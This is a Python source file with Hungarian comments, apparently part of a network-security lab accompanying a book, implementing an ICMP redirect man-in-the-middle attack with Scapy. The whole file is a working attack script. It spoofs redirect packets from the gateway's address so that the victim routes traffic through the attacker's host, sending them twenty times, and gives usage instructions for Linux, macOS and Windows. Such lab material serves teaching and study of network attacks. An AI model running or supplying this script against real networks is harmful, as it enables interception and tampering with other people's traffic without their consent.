#!/usr/bin/env python3
r"""Gateway MITM ICMP Redirect-del: az áldozatnak azt hazudjuk, hogy a gateway
a támadón át érhető el egy adott cél felé.

Futtatás (Linux/macOS): sudo python attacker/icmp_redirect.py eth0 <victim_ip> <gateway_ip> [prefix]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\icmp_redirect.py "Ethernet" <victim_ip> <gateway_ip> [prefix]

Megjegyzés: a demonstrációhoz az áldozat VM-en engedélyezni kell a redirecteket.
Linux: sudo sysctl -w net.ipv4.conf.all.accept_redirects=1
macOS/Windows: használj Linux áldozat VM-et a 12. fázishoz (lásd a könyv 22. részét).
"""
import sys, time
from scapy.all import Ether, IP, ICMP, sendp, conf, arping

from _common import pick_iface, mac_of, ip_of, ensure_utf8_stdout, ensure_privileges

def resolve(ip, iface):
    ans, _ = arping(ip, iface=iface, verbose=0)
    return ans[0][1].src

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim = sys.argv[2] if len(sys.argv) > 2 else None
    gateway = sys.argv[3] if len(sys.argv) > 3 else None
    if not victim or not gateway:
        print("[HIBA] Hiányzó az áldozat vagy a gateway IP-címe. Használat: "
              "python icmp_redirect.py <iface> <victim_ip> <gateway_ip> [prefix]",
              file=sys.stderr)
        sys.exit(1)
    prefix = sys.argv[4] if len(sys.argv) > 4 else "0.0.0.0/0"
    conf.iface = iface
    vmac = resolve(victim, iface)
    att_ip = ip_of(iface) or "172.16.10.66"
    target_ip = prefix.split("/")[0]
    pkt = (Ether(src=mac_of(iface), dst=vmac) /
           IP(src=gateway, dst=victim) /              # "a gateway-től"
           ICMP(type=5, code=1, gw=att_ip) /          # redirect host, a támadón át
           IP(src=victim, dst=target_ip))
    print(f"[*] ICMP redirectek: {victim} felé, a gateway-nek kiadva magunkat ({gateway})...")
    try:
        for _ in range(20):
            sendp(pkt, verbose=0, iface=iface)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    print("[!] A PC-V-n a platformnak megfelelő route-paranccsal nézheted meg "
          "(Linux: ip route, macOS: netstat -rn, Windows: route print).")

if __name__ == "__main__":
    main()
